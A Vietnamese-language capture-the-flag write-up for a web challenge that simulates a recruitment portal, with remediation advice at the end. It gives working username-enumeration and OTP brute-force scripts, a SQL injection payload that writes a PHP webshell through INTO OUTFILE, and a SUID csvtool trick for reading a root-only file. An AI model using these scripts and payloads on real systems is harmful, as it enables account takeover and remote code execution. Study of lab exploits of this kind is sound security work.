# LYKNCTF - FU Career Writeup

> Challenge: FU Career  
> Category: Web  
> Goal: Escalate privileges to admin and achieve Remote Code Execution  
> Solved flag: `LYKN{default_credential_sqli2rce_r0n4d0_m3ss1}`

## 1. Challenge Info

FU Career là một web challenge mô phỏng cổng tuyển dụng. Candidate có thể đăng ký tài khoản, đăng nhập, nộp CV và theo dõi trạng thái hồ sơ. HR admin có dashboard nội bộ để quản lý CV và preview file ứng viên.

Mục tiêu của đề:

```text
Escalate your privileges to admin and achieve Remote Code Execution (RCE).
```

![Challenge info](assets/lyknctf-writeup/01-challenge-info.svg)

Sơ đồ tổng quan chain:

![Attack chain](assets/lyknctf-writeup/attack-chain.svg)

## 2. Recon Ban Đầu

Target instance có dạng:

```text
http://<instance-id>.51.79.140.18.nip.io:8080
```

Các endpoint quan trọng sau khi quan sát UI/source:

```text
/login.php
/register.php
/forgot.php
/reset.php
/dashboard.php
/admin.php
/preview.php
/upload.php
/uploads/
```

![Home page](assets/lyknctf-writeup/02-home-page.svg)

Trang có chức năng forgot password. Đây là điểm đáng chú ý vì đề ghi `rockyou.txt will not be useful`, tức không nên brute force password thông thường.

## 3. Source Code Review

Các file quan trọng trong source:

```text
forplayer/src/config.php
forplayer/src/forgot.php
forplayer/src/reset.php
forplayer/src/admin.php
forplayer/src/preview.php
forplayer/init.sql
forplayer/mysql.cnf
forplayer/Dockerfile
```

### 3.1. Reset OTP Yếu

Trong `forgot.php`, OTP được tạo bằng 4 chữ số:

```php
$otp = sprintf("%04d", mt_rand(0, 9999));
```

Trong `reset.php`, không có rate limit, không có lockout theo IP/user/session. Vì vậy có thể brute force từ `0000` tới `9999`.

### 3.2. Admin Preview SQL Injection

Trong `preview.php`:

```php
$cv_id = $_POST['cv_id'] ?? '';
$query = "SELECT * FROM cv_submissions WHERE id = $cv_id";
$result = @mysqli_query($conn, $query);
```

`cv_id` được nối trực tiếp vào SQL query, không ép kiểu và không dùng prepared statement.

### 3.3. Điều Kiện Dẫn Tới RCE

Trong `init.sql`, MySQL app user có quyền `FILE`:

```sql
GRANT FILE ON *.* TO 'ctf'@'localhost';
```

Trong `mysql.cnf`, `secure_file_priv` bị tắt:

```ini
secure_file_priv = ""
```

Trong `Dockerfile`, thư mục uploads writable:

```dockerfile
RUN mkdir -p /var/www/html/uploads \
    && echo "Seed CV for recruitment review." > /var/www/html/uploads/seed_cv.txt \
    && chmod 777 /var/www/html/uploads
```

Vì vậy SQL injection có thể ghi file PHP vào webroot bằng `INTO OUTFILE`.

### 3.4. Local Privilege Escalation

Trong `Dockerfile`:

```dockerfile
RUN chmod u+s /usr/bin/csvtool

COPY part2.txt /part2.txt
RUN chmod 0400 /part2.txt && chown root:root /part2.txt
```

Webshell chạy dưới user `www-data`, không đọc trực tiếp được `/part2.txt`. Nhưng `csvtool` có SUID nên có thể dùng để đọc part2.

## 4. Tìm Username Admin

Ban đầu thử `admin` nhưng live instance báo không tồn tại. Sau đó enum các username từ hint/source/UI.

Script enum:

```python
import requests

BASE = "http://<instance-id>.51.79.140.18.nip.io:8080"

headers = {
    "User-Agent": "Mozilla/5.0"
}

candidates = [
    "admin",
    "administrator",
    "hr",
    "hradmin",
    "hr.admin",
    "admin.hr",
    "recruiter",
    "recruitment",
    "talent",
    "talent.acquisition",
    "lan",
    "ntlan",
    "lannt",
    "lan.nt",
    "nt.lan",
    "lan.nt.hr",
    "hr.lan.nt",
    "nguyenthilan",
    "nguyen.thi.lan",
    "thi.lan",
    "lan.nguyen",
    "nguyen.lan",
    "fpt.hr",
    "fptcareer",
    "career",
    "career.hr",
    "fedu.hr",
    "fedu-career",
    "fpteducation",
    "candidate.demo",
]

for username in candidates:
    s = requests.Session()
    s.headers.update(headers)

    r = s.post(
        BASE + "/forgot.php",
        data={"username": username},
        allow_redirects=False,
    )

    location = r.headers.get("Location", "")
    if r.status_code == 302 and "reset.php" in location:
        print("[+] valid username:", username, "->", location)
    else:
        print("[-]", username)
```

Lần enum đầu chỉ thấy:

```text
[+] valid username: candidate.demo -> reset.php?username=candidate.demo
```

![Candidate username enum](assets/lyknctf-writeup/03-username-enum-candidate-only.svg)

Sau khi kiểm tra footer của trang, thấy email HR:

```text
hr.fehn@fe.edu.vn
```

Thử phần local-part của email:

```text
hr.fehn
```

Kết quả:

```text
[+] valid hr.fehn reset.php?username=hr.fehn
```

![HR username enum](assets/lyknctf-writeup/04-enum-hr-fehn.svg)

## 5. Brute Force OTP

Reset password cho `hr.fehn`:

```python
import requests

BASE = "http://<instance-id>.51.79.140.18.nip.io:8080"
USER = "hr.fehn"
PASS = "P@ssw0rd123"

headers = {
    "User-Agent": "Mozilla/5.0"
}

s = requests.Session()
s.headers.update(headers)

s.post(BASE + "/forgot.php", data={"username": USER})

for i in range(10000):
    otp = f"{i:04d}"
    r = s.post(
        BASE + f"/reset.php?username={USER}",
        data={
            "otp": otp,
            "password": PASS,
        },
        allow_redirects=False,
    )

    if r.status_code == 302 and "login.php" in r.headers.get("Location", ""):
        print("[+] OTP:", otp)
        break
```

Ví dụ output lúc solve:

```text
[+] OTP: 4209
```

![OTP brute force](assets/lyknctf-writeup/05-otp-bruteforce.svg)

Sau đó login:

```text
username: hr.fehn
password: P@ssw0rd123
```

## 6. Sai Hướng: candidate.demo Không Phải Admin

Trong quá trình solve, reset được `candidate.demo`, nhưng dashboard chỉ hiện role `Applicant`.

![Applicant dashboard](assets/lyknctf-writeup/06-user-dashboard-applicant.svg)

Khi gọi `preview.php` bằng session của `candidate.demo`, app redirect về dashboard:

```bash
curl -i \
  -H "User-Agent: Mozilla/5.0" \
  -b "PHPSESSID=<CANDIDATE_SESSION>" \
  -X POST \
  -d "cv_id=1" \
  "http://<instance-id>.51.79.140.18.nip.io:8080/preview.php"
```

Kết quả:

```text
HTTP/1.1 302 Found
Location: dashboard.php
```

Lưu ý quan trọng: nếu dùng `curl` mặc định không có `User-Agent` giống browser, server có thể trả:

```text
HTTP/1.1 403 Forbidden
```

Điều này từng gây nhiễu lúc solve. Cần thêm:

```bash
-H "User-Agent: Mozilla/5.0"
```

## 7. Admin Dashboard Và Part 1

Sau khi login `hr.fehn`, vào:

```text
/dashboard.php
```

App chuyển tới `/admin.php`.

Trong admin dashboard có part1:

```text
LYKN{default_cred
```

![Admin dashboard part1](assets/lyknctf-writeup/07-admin-dashboard-part1.svg)

Có thể xác nhận qua webshell sau này bằng:

```bash
grep -n part /var/www/html/admin.php
```

Kết quả lúc solve:

```text
17:      <h2>part1: LYKN{default_cred</h2>
```

## 8. Khai Thác SQLi Ở preview.php

Test request hợp lệ:

```bash
curl -i \
  -H "User-Agent: Mozilla/5.0" \
  -b "PHPSESSID=<ADMIN_SESSION>" \
  -X POST \
  -d "cv_id=1" \
  "http://<instance-id>.51.79.140.18.nip.io:8080/preview.php"
```

Vì query trả về 9 cột trong bảng `cv_submissions`, payload `UNION SELECT` cần đủ 9 giá trị.

Webshell PHP:

```php
<?php system($_GET['c']);?>
```

Hex:

```text
0x3c3f7068702073797374656d28245f4745545b2763275d293b3f3e
```

Payload ghi webshell:

```bash
curl -i \
  -H "User-Agent: Mozilla/5.0" \
  -b "PHPSESSID=<ADMIN_SESSION>" \
  -X POST \
  --data-urlencode "cv_id=0 UNION SELECT 1,1,0x3c3f7068702073797374656d28245f4745545b2763275d293b3f3e,4,5,6,7,8,9 INTO OUTFILE '/var/www/html/uploads/shell2.php'-- -" \
  "http://<instance-id>.51.79.140.18.nip.io:8080/preview.php"
```

![Preview SQLi request](assets/lyknctf-writeup/08-preview-sqli-request.svg)

Ghi chú:

- Dùng `--data-urlencode` để tránh lỗi encode payload.
- `INTO OUTFILE` không ghi đè file cũ. Nếu file đã tồn tại, đổi tên sang `shell3.php`, `a.php`, ...
- Sau khi ghi file, response có thể không đẹp hoặc redirect, nhưng file vẫn có thể đã được tạo.

## 9. Xác Nhận RCE

Truy cập:

```text
http://<instance-id>.51.79.140.18.nip.io:8080/uploads/shell2.php?c=id
```

Output lúc solve:

```text
1 1 uid=33(www-data) gid=33(www-data) groups=33(www-data) 4 5 6 7 8 9
```

![RCE id](assets/lyknctf-writeup/09-rce-id.svg)

Các số `1 1 4 5 6 7 8 9` là rác sinh ra do nội dung webshell được ghi từ `UNION SELECT`. Phần quan trọng là:

```text
uid=33(www-data)
```

## 10. Đọc Part 2

Đọc `/part2.txt` bằng SUID `csvtool`:

```text
http://<instance-id>.51.79.140.18.nip.io:8080/uploads/shell2.php?c=/usr/bin/csvtool%20cat%20/part2.txt
```

Output lúc solve:

```text
1 1 ential_sqli2rce_r0n4d0_m3ss1} 4 5 6 7 8 9
```

![Read part2](assets/lyknctf-writeup/10-read-part2.svg)

Part2 thật là:

```text
ential_sqli2rce_r0n4d0_m3ss1}
```

Đừng lấy các giá trị rác `1 1` hoặc `4 5 6 7 8 9` vào flag.

## 11. Ghép Flag

Part1:

```text
LYKN{default_cred
```

Part2:

```text
ential_sqli2rce_r0n4d0_m3ss1}
```

Ghép trực tiếp:

```text
LYKN{default_credential_sqli2rce_r0n4d0_m3ss1}
```

![Correct submit](assets/lyknctf-writeup/11-correct-submit.svg)

## 12. Timeline Quá Trình Solve

```text
1. Đọc mô tả: cần leo quyền admin và RCE.
2. Recon route login/register/forgot/dashboard/upload.
3. Thử username admin nhưng không tồn tại.
4. Enum ra candidate.demo nhưng role chỉ là Applicant.
5. Gặp 403 khi dùng curl, phát hiện cần User-Agent browser.
6. Recon footer/email HR, suy luận username hr.fehn.
7. Forgot password cho hr.fehn, brute force OTP 0000-9999.
8. Reset password hr.fehn thành công, login HR admin.
9. Vào admin.php lấy part1: LYKN{default_cred
10. Khai thác SQLi ở preview.php qua cv_id.
11. Dùng INTO OUTFILE ghi shell2.php vào /var/www/html/uploads.
12. Gọi shell2.php?c=id xác nhận RCE dưới www-data.
13. Dùng /usr/bin/csvtool cat /part2.txt đọc part2.
14. Ghép flag và submit thành công.
```

## 13. Root Cause

Các lỗi bảo mật dẫn tới chain hoàn chỉnh:

```text
Weak password reset
  -> OTP 4 digits
  -> no rate limit
  -> username enumeration

Broken access path
  -> admin account takeover

SQL injection
  -> raw cv_id in SELECT query

Dangerous MySQL privilege
  -> FILE privilege
  -> secure_file_priv disabled

Unsafe webroot write
  -> writable /var/www/html/uploads
  -> PHP execution in uploads

SUID misconfiguration
  -> csvtool SUID
  -> read root-only /part2.txt
```

## 14. Cách Vá

Password reset:

```text
- Không dùng OTP 4 chữ số.
- Dùng token random dài, một lần dùng.
- Thêm rate limit theo username/IP/session.
- Không tiết lộ username tồn tại hay không.
- Log và alert khi có nhiều lần nhập OTP sai.
```

SQL injection:

```php
$cv_id = (int) ($_POST['cv_id'] ?? 0);
$stmt = $conn->prepare("SELECT * FROM cv_submissions WHERE id = ?");
$stmt->bind_param("i", $cv_id);
$stmt->execute();
$result = $stmt->get_result();
```

MySQL hardening:

```text
- Không cấp FILE privilege cho app user.
- Bật secure_file_priv.
- Không cho MySQL ghi vào webroot.
```

Upload hardening:

```text
- Lưu file upload ngoài webroot.
- Không cho thực thi PHP trong thư mục uploads.
- Kiểm tra MIME/content thay vì chỉ extension.
```

Linux hardening:

```text
- Không set SUID cho csvtool.
- Audit SUID binary định kỳ:
  find / -perm -4000 -type f 2>/dev/null
```
